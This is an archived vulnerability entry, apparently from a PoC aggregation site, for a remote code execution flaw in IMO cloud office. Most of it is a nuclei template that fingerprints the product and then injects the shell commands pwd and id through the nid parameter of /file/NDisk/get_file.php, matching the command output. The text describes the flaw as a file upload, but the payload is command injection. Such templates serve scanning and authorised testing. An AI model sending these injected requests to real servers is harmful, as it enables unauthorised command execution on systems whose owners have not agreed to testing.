---
title: 'imo-rce: IMO - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: IMO
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/imo/imo-rce.yaml
biupoc_url: https://poc.biu.life/ti/GwBJCw4RJqHORgU9lbn2Vo8n55Ud4bqhOOQpBwhlkWZUPxXc8HuG8npI8bXic53PjRLV_dLk48v4IS07
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-XXXX/imo-rce.yaml
---

# imo-rce: IMO - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GwBJCw4RJqHORgU9lbn2Vo8n55Ud4bqhOOQpBwhlkWZUPxXc8HuG8npI8bXic53PjRLV_dLk48v4IS07) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：IMO
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The lax filtering of imo cloud office/file/NDisk/get_file.php allows unlimited file uploads. Attackers can directly obtain website permissions through this vulnerability.

## PoC

```yaml
id: imo-rce

info:
  name: IMO - Remote Code Execution
  author: ritikchaddha
  severity: critical
  description: |
    The lax filtering of imo cloud office/file/NDisk/get_file.php allows unlimited file uploads. Attackers can directly obtain website permissions through this vulnerability.
  reference:
    - https://www.henry4e36.top/index.php/archives/130.html#cl-1
    - https://forum.butian.net/article/213
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-78
  metadata:
    max-request: 3
  tags: imo,rce,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET / HTTP/1.1
        Host: {{Hostname}}

    host-redirects: true
    max-redirects: 2
    matchers:
      - type: word
        part: body
        words:
          - 'imo'
        case-insensitive: true
        internal: true

  - raw:
      - |
        GET /file/NDisk/get_file.php?cid=1&nid=;pwd; HTTP/1.1
        Host: {{Hostname}}

      - |
        GET /file/NDisk/get_file.php?cid=1&nid=;id; HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: regex
        part: body_1
        regex:
          - 'home/www/html/[^"]*/file/NDisk'

      - type: regex
        part: body_2
        regex:
          - "uid=[0-9]+.*gid=[0-9]+.*"
# digest: 490a004630440220058497202047e0112f48c8b28f7c6e6b4176664f4d9fa13c0d68faa5cb530bd1022057fbbdc8102b7a80c61520f2c4f7608d84bf1feb0bf7044f16da4600408bf6d3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_imo-rce-imo-remote-code-execution.yaml`](../../pocs/2025/2025_imo-rce-imo-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/imo/imo-rce.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.0.0
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2024/CVE-2024-XXXX/imo-rce.yaml
